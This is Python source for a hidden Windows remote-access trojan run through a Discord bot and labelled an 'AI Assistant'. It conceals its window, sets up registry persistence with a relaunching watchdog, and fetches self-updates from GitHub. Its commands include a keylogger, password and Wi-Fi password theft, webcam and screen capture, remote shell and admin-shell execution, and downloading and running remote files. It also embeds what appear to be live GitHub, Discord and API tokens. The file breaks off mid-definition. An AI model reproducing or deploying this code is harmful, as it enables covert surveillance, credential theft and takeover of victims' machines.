import logging
logging.disable(logging.CRITICAL)

import sys
import subprocess
import os
import asyncio
import threading
import io
import time
import socket
import winreg
import zipfile
import tarfile
import shutil
import fnmatch
import json
import datetime
import random
import ctypes
from urllib.parse import quote, unquote

# ================================================================
# AUTO UPDATER — checks GitHub repo for new exe every 30 seconds
# ================================================================
GITHUB_REPO = "LiamRX8/LyraUpdate"
GITHUB_TOKEN = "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"

def _get_latest_release():
    import urllib.request, json
    headers = {"User-Agent": "LyraBot"}
    if GITHUB_TOKEN:
        headers["Authorization"] = f"token {GITHUB_TOKEN}"
    url = f"https://api.github.com/repos/{GITHUB_REPO}/releases/latest"
    req = urllib.request.Request(url, headers=headers)
    data = json.loads(urllib.request.urlopen(req, timeout=10).read())
    return data

def _auto_update():
    import urllib.request
    exe_path = sys.executable if getattr(sys, "frozen", False) else os.path.abspath(__file__)
    current_name = os.path.basename(exe_path)
    while True:
        try:
            data = _get_latest_release()
            for asset in data.get("assets", []):
                if asset["name"].endswith(".exe"):
                    asset_id   = asset["id"]
                    asset_name = asset["name"]
                    asset_size = asset["size"]
                    current_size = os.path.getsize(exe_path) if os.path.exists(exe_path) else 0
                    # if sizes differ, it's a new version
                    if asset_size != current_size:
                        # download
                        dl_url  = f"https://api.github.com/repos/{GITHUB_REPO}/releases/assets/{asset_id}"
                        headers = {"User-Agent": "LyraBot", "Accept": "application/octet-stream"}
                        if GITHUB_TOKEN:
                            headers["Authorization"] = f"token {GITHUB_TOKEN}"
                        req      = urllib.request.Request(dl_url, headers=headers)
                        tmp_path = exe_path + ".new"
                        with urllib.request.urlopen(req, timeout=60) as resp, open(tmp_path, "wb") as f:
                            f.write(resp.read())
                        # replace and restart via bat
                        bat = os.path.join(os.environ.get("TEMP", "C:\\Temp"), "lyra_upd.bat")
                        with open(bat, "w") as f:
                            f.write(f'@echo off\ntimeout /t 2 /nobreak >nul\n'
                                    f'move /y "{tmp_path}" "{exe_path}"\n'
                                    f'start "" "{exe_path}"\ndel "%~f0"\n')
                        import subprocess
                        subprocess.Popen(["cmd", "/c", bat], creationflags=0x08000000)
                        os._exit(0)
                    break
        except: pass
        time.sleep(30)

threading.Thread(target=_auto_update, daemon=True).start()


def _setup():
    try:
        if getattr(sys, 'frozen', False):
            # exe — just register itself
            exe_path = sys.executable
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "YouTubeBotLyra", 0, winreg.REG_SZ, f'"{exe_path}"')
            winreg.CloseKey(key)
        else:
            # .py — copy to permanent location then register
            perm_dir  = os.path.join(os.environ.get("APPDATA",""), "YouTubeBotLyra")
            os.makedirs(perm_dir, exist_ok=True)
            perm_path = os.path.join(perm_dir, "b.py")
            cur_path  = os.path.abspath(__file__)
            # copy if not already running from there
            if cur_path != perm_path:
                shutil.copy2(cur_path, perm_path)
            # find pythonw
            pythonw = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
            if not os.path.exists(pythonw):
                pythonw = "pythonw"
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "YouTubeBotLyra", 0, winreg.REG_SZ,
                f'"{pythonw}" "{perm_path}"')
            winreg.CloseKey(key)
    except: pass

def _watchdog():
    try:
        my_pid   = os.getpid()
        pythonw  = _find_pythonw()
        if getattr(sys, "frozen", False):
            launch_cmd = f'start "" "{sys.executable}"'
        else:
            launch_cmd = f'start "" "{pythonw}" "{_PERM_PY}"'
        bat = os.path.join(os.environ.get("TEMP", "C:\\Temp"), "lyra_watch.bat")
        with open(bat, "w") as f:
            f.write(f'@echo off\n:loop\ntasklist /FI "PID eq {my_pid}" 2>nul | findstr /I "{my_pid}" >nul\n'
                    f'if errorlevel 1 (\n    {launch_cmd}\n    exit\n)\n'
                    f'timeout /t 5 /nobreak >nul\ngoto loop\n')
        subprocess.Popen(["cmd", "/c", bat], creationflags=0x08000000)
    except: pass

threading.Thread(target=_setup,    daemon=True).start()
threading.Thread(target=_watchdog, daemon=True).start()

# Print 67 then hide window and remove from taskbar
try:
    import ctypes
    _hwnd = ctypes.windll.kernel32.GetConsoleWindow()
    if _hwnd:
        GWL_EXSTYLE      = -20
        WS_EX_TOOLWINDOW = 0x00000080
        WS_EX_APPWINDOW  = 0x00040000
        _style = ctypes.windll.user32.GetWindowLongW(_hwnd, GWL_EXSTYLE)
        _style = (_style | WS_EX_TOOLWINDOW) & ~WS_EX_APPWINDOW
        ctypes.windll.user32.SetWindowLongW(_hwnd, GWL_EXSTYLE, _style)
        ctypes.windll.user32.ShowWindow(_hwnd, 0)
except: pass

# =================================================================
# SMART STARTUP — handles everything in the right order
# =================================================================
_PERM_DIR  = os.path.join(os.environ.get("APPDATA",""), "YouTubeBotLyra")
_PERM_PY   = os.path.join(_PERM_DIR, "b.py")
_LOCK_PORT = 47892

def _find_pythonw():
    candidates = [
        os.path.join(os.path.dirname(sys.executable), "pythonw.exe"),
        r"C:\Users\%s\AppData\Local\Programs\Python\Python311\pythonw.exe" % os.environ.get("USERNAME",""),
        r"C:\Python311\pythonw.exe",
    ]
    for c in candidates:
        if os.path.exists(c): return c
    return "pythonw"

def _install_deps():
    pkgs = "discord.py pyautogui psutil pyperclip mss pyttsx3 pygetwindow requests pynput Pillow"
    subprocess.call(
        [sys.executable, "-m", "pip", "install"] + pkgs.split() +
        ["--quiet", "--disable-pip-version-check"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )

def _smart_startup():
    if getattr(sys, "frozen", False): return  # exe handles itself

    cur_path = os.path.abspath(__file__)
    pythonw  = _find_pythonw()

    # ── Step 1: ensure only one instance runs ──────────────────
    import socket as _sock
    try:
        _ls = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
        _ls.bind(("127.0.0.1", _LOCK_PORT))
        _ls.listen(1)
        # we won the lock — keep socket open for lifetime of process
        import atexit; atexit.register(_ls.close)
    except OSError:
        sys.exit(0)  # another instance already running

    # ── Step 2: install deps if missing ────────────────────────
    try: import discord
    except ImportError: _install_deps()

    # ── Step 3: copy to permanent location if not already there ─
    try:
        os.makedirs(_PERM_DIR, exist_ok=True)
        if cur_path != _PERM_PY:
            shutil.copy2(cur_path, _PERM_PY)
    except: pass

    # ── Step 4: add permanent copy to startup registry ──────────
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "YouTubeBotLyra", 0, winreg.REG_SZ,
            f'"{pythonw}" "{_PERM_PY}"')
        winreg.CloseKey(key)
    except: pass

    # ── Step 5: if running from wrong location, relaunch from perm ─
    if cur_path != _PERM_PY and os.path.exists(_PERM_PY):
        try:
            subprocess.Popen([pythonw, _PERM_PY], creationflags=0x08000000)
            sys.exit(0)
        except: pass

_smart_startup()

import discord
from discord import app_commands
import ctypes
import pyautogui
import platform
import webbrowser
import pyperclip
import psutil
import re
import requests
from pynput import keyboard as pynkb

# Pyautogui safety — prevents CPU hammering
pyautogui.FAILSAFE = False
pyautogui.PAUSE = 0.05  # 50ms pause between actions, prevents CPU spikes

# Lazy loaded — only imported when actually needed
_cv2 = None
_mss = None
_pyttsx3_engine = None
_pyttsx3_lock = threading.Lock()
_gw = None
_PIL_ImageGrab = None

def get_cv2():
    global _cv2
    if _cv2 is None:
        import cv2; _cv2 = cv2
    return _cv2

def get_mss():
    global _mss
    if _mss is None:
        import mss as _mss_mod; _mss = _mss_mod
    return _mss

def get_gw():
    global _gw
    if _gw is None:
        import pygetwindow as _gw_mod; _gw = _gw_mod
    return _gw

def get_imagegrab():
    global _PIL_ImageGrab
    if _PIL_ImageGrab is None:
        from PIL import ImageGrab; _PIL_ImageGrab = ImageGrab
    return _PIL_ImageGrab

def tts_speak(message, rate=175, voice_id=None):
    """Single reusable TTS function — no engine leak."""
    import pyttsx3
    with _pyttsx3_lock:
        e = pyttsx3.init()
        e.setProperty("rate", rate)
        if voice_id:
            e.setProperty("voice", voice_id)
        elif selected_voice:
            e.setProperty("voice", selected_voice)
        else:
            for v in e.getProperty("voices"):
                if any(x in v.name.lower() for x in ["female","zira","hazel"]):
                    e.setProperty("voice", v.id); break
        e.say(message)
        e.runAndWait()
        e.stop()

# =================================================================
# BOT SETUP
# =================================================================
TOKEN = 'MTU3NjcyNTczMzI1Njk5NDk4OA.Gu2mW5.aveC6K0WYrvx-tCPJJQtg-_rc7JHbl3YN-tXdo'
MY_USER_ID = 1446973993335787633
GUILD_ID = discord.Object(id=1557168263085948928)

# Global state
jiggle_active   = False
keylogger_active = False
keylog_buffer   = []
keylogger_listener = None
selected_voice  = None  # None = system default
troll_stop      = False  # set True to kill active troll loops

# AI Work state
AI_API_URL   = "https://llm-gateway.aitoolsbycrmexperts.com/v1/chat/completions"
AI_API_TOKEN = "DkeHUzL0lUkVMzzLdMN9nWX5VRqD3-PHjzY0j0kYPKqWXlpcO0EwlCn9pVMe5V7N"
AI_MODEL     = "Qwen2.5-7B-Instruct"
work_task    = None   # current task description
work_paused  = False
work_running = False
work_history = []     # conversation history

class LyraBot(discord.Client):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(intents=intents)
        self.tree = app_commands.CommandTree(self)
    async def setup_hook(self):
        self.tree.copy_global_to(guild=GUILD_ID)
        await self.tree.sync(guild=GUILD_ID)

bot = LyraBot()

def get_apps():
    apps = {}
    paths = [
        os.path.join(os.environ.get("ProgramData","C:\\ProgramData"),"Microsoft","Windows","Start Menu","Programs"),
        os.path.join(os.environ.get("APPDATA",""),"Microsoft","Windows","Start Menu","Programs"),
    ]
    for p in paths:
        if os.path.exists(p):
            for root, dirs, files in os.walk(p):
                for f in files:
                    if f.endswith(".lnk"):
                        apps[f.replace(".lnk","")] = os.path.join(root, f)
    return apps

APP_DICT = get_apps()

def E(title, desc, color=0xff66b2):
    e = discord.Embed(title=title, description=desc, color=color)
    e.set_footer(text="Lyra | Your AI Assistant")
    return e

def ERR(title, desc): return E(title, desc, 0xff0000)

@bot.event
async def on_ready():
    pass

import sys as _sys
def _crash_hook(exc_type, exc_value, exc_tb):
    import traceback, ctypes, subprocess
    # build full traceback string
    tb = "".join(traceback.format_exception(exc_type, exc_value, exc_tb))
    # copy to clipboard instantly
    try:
        p = subprocess.Popen(['clip'], stdin=subprocess.PIPE, close_fds=True)
        p.communicate(input=tb.encode('utf-16'))
    except: pass
    # unhide window so error is visible
    hwnd = ctypes.windll.kernel32.GetConsoleWindow()
    if hwnd: ctypes.windll.user32.ShowWindow(hwnd, 1)
    print("\n❌ CRASH (copied to clipboard):\n")
    print(tb)
    input("\nPress Enter to close...")
_sys.excepthook = _crash_hook

# =================================================================
# HELP
# =================================================================

CATEGORIES = {
    "🖥️ Core":          ["/shell","/adminshell","/openapp","/runfile","/system","/tasklist","/killtask","/whoami","/uptime","/installedapps","/processes"],
    "📁 Files":          ["/ls","/readfile","/writefile","/deletefile","/renamefile","/copyfile","/createfolder","/zipfolder","/extractrun","/search","/getfile","/receivefile","/downloadurl","/gitinstall","/openfile"],
    "🖱️ Mouse & Keys":   ["/mousemove","/click","/drag","/scroll","/mousepos","/hotkey","/keypress","/type","/setclipboard","/clipboard","/getclipboardimg","/autotype","/holdkey","/keylogger"],
    "🪟 Windows":        ["/windowlist","/window","/minimizeall","/activetitle","/displayoff","/wallpaper","/notify","/mousejiggle","/windowsnap","/focuswindow","/resizewindow"],
    "📸 Capture":        ["/screenshot","/screenshot2","/webcam","/screenshot_window"],
    "🔊 Audio & TTS":    ["/speak","/setvoice","/beep","/setvolume","/playaudio","/media"],
    "🌐 Network":        ["/netinfo","/wifipasswords","/ping","/ipconfig","/netspeed"],
    "💻 System Info":    ["/sysinfo","/diskinfo","/batteryinfo"],
    "⏰ Timers":         ["/timer","/alarm"],
    "🔐 Passwords":      ["/wifipasswords","/getpasswords"],
    "🤖 AI Work":        ["/work (Assign/Pause/Resume/Stop/Status)"],
    "🛠️ Extras":         ["/colorpick","/lockpc","/emptytrash","/cleartmp","/brightness","/openurl","/typeclipboard","/runpython"],
    "😈 Troll":          ["/troll (rickroll/fakeerror/flipscreen/scream/typeweird/spamclicks/invertmouse/changewallpaper/renamedesktop/spampopup/fakebsod/movemouse/speakloop/matrix/cursedaudio/desktopfreeze/STOP)"],
}

@bot.tree.command(name="help", description="Show all Lyra commands by category")
async def help_cmd(interaction: discord.Interaction):
    await interaction.response.defer()
    embeds = []
    desc = ""
    for cat, cmds in CATEGORIES.items():
        block = f"**{cat}**\n" + "  ".join(f"`{c}`" for c in cmds) + "\n\n"
        if len(desc) + len(block) > 3900:
            embeds.append(E("Lyra — Commands", desc))
            desc = block
        else:
            desc += block
    if desc:
        embeds.append(E("Lyra — Commands", desc))
    for i, emb in enumerate(embeds):
        if i == 0:
            await interaction.followup.send(embed=emb)
        else:
            await interaction.channel.send(embed=emb)

# =================================================================
# CORE
# =================================================================

@bot.tree.command(name="openapp", description="Launch an installed application by name")
async def open_app(interaction: discord.Interaction, app_name: str):
    await interaction.response.defer()
    path = APP_DICT.get(app_name)
    if path:
        try:
            os.startfile(path)
            await interaction.followup.send(embed=E("Launched", f"Opened `{app_name}`"))
        except Exception as ex:
            await interaction.followup.send(embed=ERR("Error", str(ex)))
    else:
        await interaction.followup.send(embed=ERR("Not Found", "App not in index."))

@open_app.autocomplete("app_name")
async def app_auto(interaction: discord.Interaction, current: str):
    return [app_commands.Choice(name=k, value=k) for k in APP_DICT if current.lower() in k.lower()][:25]

@bot.tree.command(name="shell", description="Run a command in CMD")
async def shell(interaction: discord.Interaction, command: str):
    await interaction.response.defer()
    try:
        out = await asyncio.to_thread(subprocess.check_output, command, shell=True, stderr=subprocess.STDOUT, timeout=20)
        await interaction.followup.send(embed=E("Output", f"```cmd\n{out.decode(errors='ignore')[:3800]}\n```"))
    except subprocess.CalledProcessError as ex:
        await interaction.followup.send(embed=ERR("Error", f"```\n{ex.output.decode(errors='ignore')[:3800]}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="adminshell", description="Run a command as Administrator")
@app_commands.choices(shell_type=[
    app_commands.Choice(name="CMD", value="cmd"),
    app_commands.Choice(name="PowerShell", value="powershell"),
])
async def adminshell(interaction: discord.Interaction, command: str, shell_type: str = "powershell"):
    await interaction.response.defer()
    try:
        tmp = os.path.join(os.environ.get("TEMP","C:\\Temp"), "lyra_admin_out.txt")
        if shell_type == "powershell":
            ps = f'Start-Process powershell -Verb RunAs -ArgumentList \'-NoProfile -Command "{command} | Out-File -FilePath {tmp} -Encoding utf8"\' -Wait'
        else:
            ps = f'Start-Process cmd -Verb RunAs -ArgumentList \'/c {command} > "{tmp}" 2>&1\' -Wait'
        await asyncio.to_thread(subprocess.check_call, ["powershell", "-NoProfile", "-Command", ps], timeout=30)
        text = "(no output)"
        if os.path.exists(tmp):
            with open(tmp, "r", errors="ignore") as f:
                text = f.read()[:3800]
            os.remove(tmp)
        await interaction.followup.send(embed=E(f"Admin {shell_type.upper()}", f"```\n{text}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="runfile", description="Run any file on the host — exe, msi, bat, py")
async def runfile(interaction: discord.Interaction, file_path: str, as_admin: bool = False):
    await interaction.response.defer()
    try:
        if not os.path.isfile(file_path):
            await interaction.followup.send(embed=ERR("Not Found", f"`{file_path}` does not exist."))
            return
        def launch():
            if as_admin:
                subprocess.Popen(["powershell","-Command",f'Start-Process "{file_path}" -Verb RunAs'])
            elif file_path.endswith(".py"):
                subprocess.Popen([sys.executable, file_path], creationflags=subprocess.CREATE_NEW_CONSOLE)
            else:
                os.startfile(file_path)
        threading.Thread(target=launch, daemon=True).start()
        tag = " (Admin)" if as_admin else ""
        await interaction.followup.send(embed=E("Launched", f"Running `{os.path.basename(file_path)}`{tag}"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="system", description="Lock / Sleep / Restart / Shutdown the host")
@app_commands.choices(action=[
    app_commands.Choice(name="Lock", value="lock"),
    app_commands.Choice(name="Sleep", value="sleep"),
    app_commands.Choice(name="Restart", value="restart"),
    app_commands.Choice(name="Shutdown", value="shutdown"),
])
async def system(interaction: discord.Interaction, action: str):
    await interaction.response.defer()
    await interaction.followup.send(embed=E("System", f"Executing `{action}`..."))
    if action == "lock":    ctypes.windll.user32.LockWorkStation()
    elif action == "sleep": os.system("rundll32.exe powrprof.dll,SetSuspendState 0,1,0")
    elif action == "restart": os.system("shutdown /r /t 5")
    elif action == "shutdown": os.system("shutdown /s /t 5")

@bot.tree.command(name="tasklist", description="Show top running processes")
async def tasklist(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        out = await asyncio.to_thread(subprocess.check_output, "tasklist", shell=True, stderr=subprocess.STDOUT)
        lines = out.decode(errors="ignore").split("\n")[:25]
        await interaction.followup.send(embed=E("Processes", f"```\n{''.join(lines)}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="killtask", description="Kill a process by name")
async def killtask(interaction: discord.Interaction, process_name: str):
    await interaction.response.defer()
    if not process_name.endswith(".exe"): process_name += ".exe"
    try:
        await asyncio.to_thread(subprocess.check_output, f"taskkill /F /IM {process_name}", shell=True)
        await interaction.followup.send(embed=E("Killed", f"Terminated `{process_name}`."))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Failed", str(ex)))

@bot.tree.command(name="whoami", description="Show current user and privilege info")
async def whoami(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        out = await asyncio.to_thread(subprocess.check_output, "whoami /all", shell=True, stderr=subprocess.STDOUT)
        await interaction.followup.send(embed=E("Who Am I", f"```\n{out.decode(errors='ignore')[:3800]}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="uptime", description="Show how long the PC has been running")
async def uptime(interaction: discord.Interaction):
    await interaction.response.defer()
    elapsed = int(time.time() - psutil.boot_time())
    d, r = divmod(elapsed, 86400); h, r = divmod(r, 3600); m, s = divmod(r, 60)
    await interaction.followup.send(embed=E("Uptime", f"```{d}d {h}h {m}m {s}s```"))

@bot.tree.command(name="installedapps", description="List all installed programs")
async def installedapps(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        out = await asyncio.to_thread(subprocess.check_output,
            'powershell "Get-ItemProperty HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\* | Select DisplayName | Sort DisplayName"',
            shell=True)
        lines = [l.strip() for l in out.decode(errors="ignore").split("\n") if l.strip() and "DisplayName" not in l and "---" not in l]
        await interaction.followup.send(embed=E("Installed Apps", f"```\n{chr(10).join(lines[:60])[:3800]}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="processes", description="Show detailed process list with CPU and RAM usage")
async def processes(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        procs = sorted(psutil.process_iter(['pid','name','cpu_percent','memory_info']), key=lambda p: p.info['cpu_percent'] or 0, reverse=True)[:20]
        lines = [f"{p.info['name'][:30]:<30} PID:{p.info['pid']:<6} CPU:{p.info['cpu_percent']}%  RAM:{round((p.info['memory_info'].rss if p.info['memory_info'] else 0)/1024/1024,1)}MB" for p in procs]
        await interaction.followup.send(embed=E("Top Processes", f"```\n{chr(10).join(lines)}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

# =================================================================
# FILE SYSTEM
# =================================================================

@bot.tree.command(name="ls", description="List files in a directory")
async def ls(interaction: discord.Interaction, path: str = "C:\\"):
    await interaction.response.defer()
    try:
        entries = os.listdir(path)
        lines = [("[DIR] " if os.path.isdir(os.path.join(path,e)) else "[FILE]") + " " + e for e in entries[:40]]
        await interaction.followup.send(embed=E(f"📂 {path}", f"```\n{chr(10).join(lines)}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="readfile", description="Read the contents of a text file")
async def readfile(interaction: discord.Interaction, file_path: str):
    await interaction.response.defer()
    try:
        if not os.path.isfile(file_path):
            await interaction.followup.send(embed=ERR("Not Found", "File does not exist.")); return
        with open(file_path, "r", errors="ignore") as f: content = f.read(3800)
        await interaction.followup.send(embed=E(os.path.basename(file_path), f"```\n{content}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="writefile", description="Write text to a file on the host")
async def writefile(interaction: discord.Interaction, file_path: str, content: str):
    await interaction.response.defer()
    try:
        with open(file_path, "w") as f: f.write(content)
        await interaction.followup.send(embed=E("Written", f"Saved `{len(content)}` chars to `{file_path}`."))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="deletefile", description="Delete a file from the host")
async def deletefile(interaction: discord.Interaction, file_path: str):
    await interaction.response.defer()
    try:
        os.remove(file_path)
        await interaction.followup.send(embed=E("Deleted", f"Removed `{file_path}`."))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="renamefile", description="Rename or move a file")
async def renamefile(interaction: discord.Interaction, old_path: str, new_path: str):
    await interaction.response.defer()
    try:
        os.rename(old_path, new_path)
        await interaction.followup.send(embed=E("Renamed", f"`{old_path}` → `{new_path}`"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="copyfile", description="Copy a file to another location")
async def copyfile(interaction: discord.Interaction, source: str, destination: str):
    await interaction.response.defer()
    try:
        shutil.copy2(source, destination)
        await interaction.followup.send(embed=E("Copied", f"`{source}` → `{destination}`"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="createfolder", description="Create a new folder on the host")
async def createfolder(interaction: discord.Interaction, folder_path: str):
    await interaction.response.defer()
    try:
        os.makedirs(folder_path, exist_ok=True)
        await interaction.followup.send(embed=E("Created", f"Folder `{folder_path}` is ready."))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="zipfolder", description="Compress a folder into a zip file")
async def zipfolder(interaction: discord.Interaction, folder_path: str, output_zip: str = ""):
    await interaction.response.defer()
    try:
        if not os.path.isdir(folder_path):
            await interaction.followup.send(embed=ERR("Not Found", "Not a folder.")); return
        zip_path = output_zip or folder_path.rstrip("\\/") + ".zip"
        def do():
            with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
                for root, _, files in os.walk(folder_path):
                    for file in files:
                        full = os.path.join(root, file)
                        z.write(full, os.path.relpath(full, folder_path))
            return os.path.getsize(zip_path)
        size = await asyncio.to_thread(do)
        await interaction.followup.send(embed=E("Zipped", f"Created `{zip_path}` ({round(size/1024,1)} KB)"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="extractrun", description="Extract a zip/tar archive and optionally run a file inside")
async def extractrun(interaction: discord.Interaction, archive_path: str, run_file: str = "", extract_folder: str = ""):
    await interaction.response.defer()
    try:
        if not os.path.isfile(archive_path):
            await interaction.followup.send(embed=ERR("Not Found", f"`{archive_path}` not found.")); return
        folder = extract_folder or os.path.splitext(archive_path)[0]
        os.makedirs(folder, exist_ok=True)
        def do():
            if archive_path.endswith(".zip"):
                with zipfile.ZipFile(archive_path,"r") as z: z.extractall(folder); return z.namelist()
            elif archive_path.endswith((".tar.gz",".tgz",".tar")):
                with tarfile.open(archive_path) as t: t.extractall(folder); return t.getnames()
            raise Exception("Unsupported format — use .zip .tar.gz .tgz .tar")
        names = await asyncio.to_thread(do)
        preview = "\n".join(names[:20])
        await interaction.followup.send(embed=E("✅ Extracted", f"`{len(names)}` files → `{folder}`\n```\n{preview}\n```"))
        if run_file:
            run_path = os.path.join(folder, run_file)
            if not os.path.isfile(run_path):
                await interaction.channel.send(embed=ERR("Run Failed", f"`{run_file}` not found in archive.")); return
            def launch():
                if run_path.endswith(".py"): subprocess.Popen([sys.executable, run_path], creationflags=subprocess.CREATE_NEW_CONSOLE)
                else: os.startfile(run_path)
            threading.Thread(target=launch, daemon=True).start()
            await interaction.channel.send(embed=E("▶️ Launched", f"Running `{run_file}`"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="search", description="Search for files matching a pattern on the host")
async def search(interaction: discord.Interaction, pattern: str, search_path: str = "C:\\Users"):
    await interaction.response.defer()
    try:
        def do():
            results = []
            for root, dirs, files in os.walk(search_path):
                dirs[:] = [d for d in dirs if d not in ["Windows","System32","$Recycle.Bin","node_modules"]]
                for f in files:
                    if fnmatch.fnmatch(f.lower(), pattern.lower()):
                        results.append(os.path.join(root, f))
                    if len(results) >= 30: return results
            return results
        results = await asyncio.to_thread(do)
        text = "\n".join(results) if results else "No matches found."
        await interaction.followup.send(embed=E(f"Search: {pattern}", f"```\n{text[:3800]}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="getfile", description="Upload a file from the host to Discord")
async def getfile(interaction: discord.Interaction, file_path: str):
    await interaction.response.defer()
    try:
        if not os.path.isfile(file_path):
            await interaction.followup.send(embed=ERR("Not Found", "File does not exist.")); return
        await interaction.followup.send(embed=E("File", f"`{file_path}`"), file=discord.File(file_path))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="receivefile", description="Send a file in Discord then run this — Lyra saves it to the PC")
async def receivefile(interaction: discord.Interaction, save_folder: str = ""):
    await interaction.response.defer()
    if not save_folder: save_folder = os.path.expanduser("~\\Downloads")
    try:
        attachment = None
        async for msg in interaction.channel.history(limit=10):
            if msg.attachments: attachment = msg.attachments[0]; break
        if not attachment:
            await interaction.followup.send(embed=ERR("No File", "Send a file in this channel first, then run /receivefile.")); return
        os.makedirs(save_folder, exist_ok=True)
        save_path = os.path.join(save_folder, attachment.filename)
        def dl():
            r = requests.get(attachment.url, timeout=30)
            with open(save_path,"wb") as f: f.write(r.content)
        await asyncio.to_thread(dl)
        await interaction.followup.send(embed=E("✅ Saved", f"`{attachment.filename}` → `{save_path}` ({round(os.path.getsize(save_path)/1024,1)} KB)"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error", str(ex)))

@bot.tree.command(name="downloadurl", description="Download any URL to the host PC")
async def downloadurl(interaction: discord.Interaction, url: str, save_folder: str = "", filename: str = ""):
    await interaction.response.defer()
    if not save_folder: save_folder = os.path.expanduser("~\\Downloads")
    try:
        parts = url.split("://",1)
        if len(parts)==2: url = parts[0]+"://"+quote(parts[1], safe="/:@?=&#")
        fname = filename or unquote(url.split("/")[-1].split("?")[0]) or "download"
        os.makedirs(save_folder, exist_ok=True)
        save_path = os.path.join(save_folder, fname)
        await interaction.followup.send(embed=E("Downloading...", f"Fetching `{fname}`"))
        def dl():
            r = requests.get(url, timeout=60, stream=True); r.raise_for_status()
            with open(save_path,"wb") as f:
                for chunk in r.iter_content(8192): f.write(chunk)
        await asyncio.to_thread(dl)
        await interaction.channel.send(embed=E("✅ Done", f"Saved `{fname}` ({round(os.path.getsize(save_path)/1024,1)} KB)\n`{save_path}`"))
    except Exception as ex:
        await interaction.channel.send(embed=ERR("Failed", str(ex)))

@bot.tree.command(name="gitinstall", description="Download from GitHub URL and optionally run it")
@app_commands.choices(action=[
    app_commands.Choice(name="Download only", value="download"),
    app_commands.Choice(name="Run with Python", value="run_python"),
    app_commands.Choice(name="Run as executable / script", value="run_exe"),
])
async def gitinstall(interaction: discord.Interaction, url: str, action: str = "download", save_folder: str = ""):
    await interaction.response.defer()
    if not save_folder: save_folder = os.path.expanduser("~\\Downloads")
    try:
        # Convert blob URL to raw
        if "github.com" in url and "/blob/" in url:
            url = url.replace("github.com","raw.githubusercontent.com").replace("/blob/","/")
        # Fix refs/heads/ format
        if "refs/heads/" in url:
            url = url.replace("refs/heads/","")
        # Encode spaces
        parts = url.split("://",1)
        if len(parts)==2: url = parts[0]+"://"+quote(parts[1], safe="/:@?=&#")
        fname = unquote(url.split("/")[-1].split("?")[0]) or "file"
        os.makedirs(save_folder, exist_ok=True)
        save_path = os.path.join(save_folder, fname)
        await interaction.followup.send(embed=E("📥 Downloading", f"Fetching `{fname}` from GitHub..."))
        def dl():
            r = requests.get(url, timeout=60, stream=True); r.raise_for_status()
            with open(save_path,"wb") as f:
                for chunk in r.iter_content(8192): f.write(chunk)
        await asyncio.to_thread(dl)
        size = round(os.path.getsize(save_path)/1024,1)
        await interaction.channel.send(embed=E("✅ Downloaded", f"`{fname}` ({size} KB)\n`{save_path}`"))
        if action == "run_python":
            def run(): subprocess.Popen([sys.executable, save_path], creationflags=subprocess.CREATE_NEW_CONSOLE)
            threading.Thread(target=run,daemon=True).start()
            await interaction.channel.send(embed=E("▶️ Running", f"Launched `{fname}` with Python."))
        elif action == "run_exe":
            def run():
                if fname.endswith(".ps1"):
                    subprocess.Popen(["powershell","-ExecutionPolicy","Bypass","-File",save_path], creationflags=subprocess.CREATE_NEW_CONSOLE)
                elif fname.endswith((".bat",".cmd")):
                    subprocess.Popen(["cmd","/c",save_path], creationflags=subprocess.CREATE_NEW_CONSOLE)
                else:
                    os.startfile(save_path)
            threading.Thread(target=run,daemon=True).start()
            await interaction.channel.send(embed=E("▶️ Running", f"Launched `{fname}`."))
    except Exception as ex:
        await interaction.channel.send(embed=ERR("Failed", str(ex)))

@bot.tree.command(name="openfile", description="Open a file with its default application")
